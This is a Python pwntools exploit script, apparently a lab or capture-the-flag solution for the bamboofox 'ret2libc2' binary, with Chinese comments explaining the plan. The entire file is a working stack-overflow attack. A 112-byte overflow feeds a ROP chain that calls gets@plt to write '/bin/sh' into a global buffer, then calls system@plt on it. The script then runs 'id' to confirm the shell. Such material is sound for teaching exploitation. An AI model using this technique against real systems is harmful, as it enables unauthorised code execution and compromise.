#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-5 ret2libc2（bamboofox）
思路：开 NX。有 system@plt 但全程序无 "/bin/sh" 字符串。
     利用 gets@plt 把 "/bin/sh" 读进可写的全局区 buf2(0x804a080)，
     再调用 system(buf2)。gets 与 system 之间用 pop ebx;ret 平衡栈
     （弹掉 gets 的参数），形成两段连续的 ROP。
payload: overflow + gets@plt + pop_ebx_ret + buf2 + system@plt + 占位 + buf2
第二次输入: "/bin/sh"
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './ret2libc2'
io = process(BIN)

offset      = 112
gets_plt    = 0x8048460
system_plt  = 0x8048490
pop_ebx_ret = 0x804843d
buf2        = 0x804a080

io.recvuntil(b'What do you think ?')
payload = flat([
    b'A' * offset,
    gets_plt, pop_ebx_ret, buf2,     # gets(buf2)，随后 pop 平衡栈
    system_plt, 0xdeadbeef, buf2,    # system(buf2)
])
io.sendline(payload)
io.sendline(b'/bin/sh')              # 由 gets 写入 buf2

io.sendline(b'echo RET2LIBC2_PWNED; id')
_out = io.recvuntil(b'groups', timeout=5)
try:
    _out += io.recv(timeout=0.5)
except Exception:
    pass
import sys as _s; _s.stdout.write(_out.decode('utf-8','replace')); _s.stdout.flush()
log.success('ret2libc2: shell obtained!')
io.sendline(b'exit')
io.wait()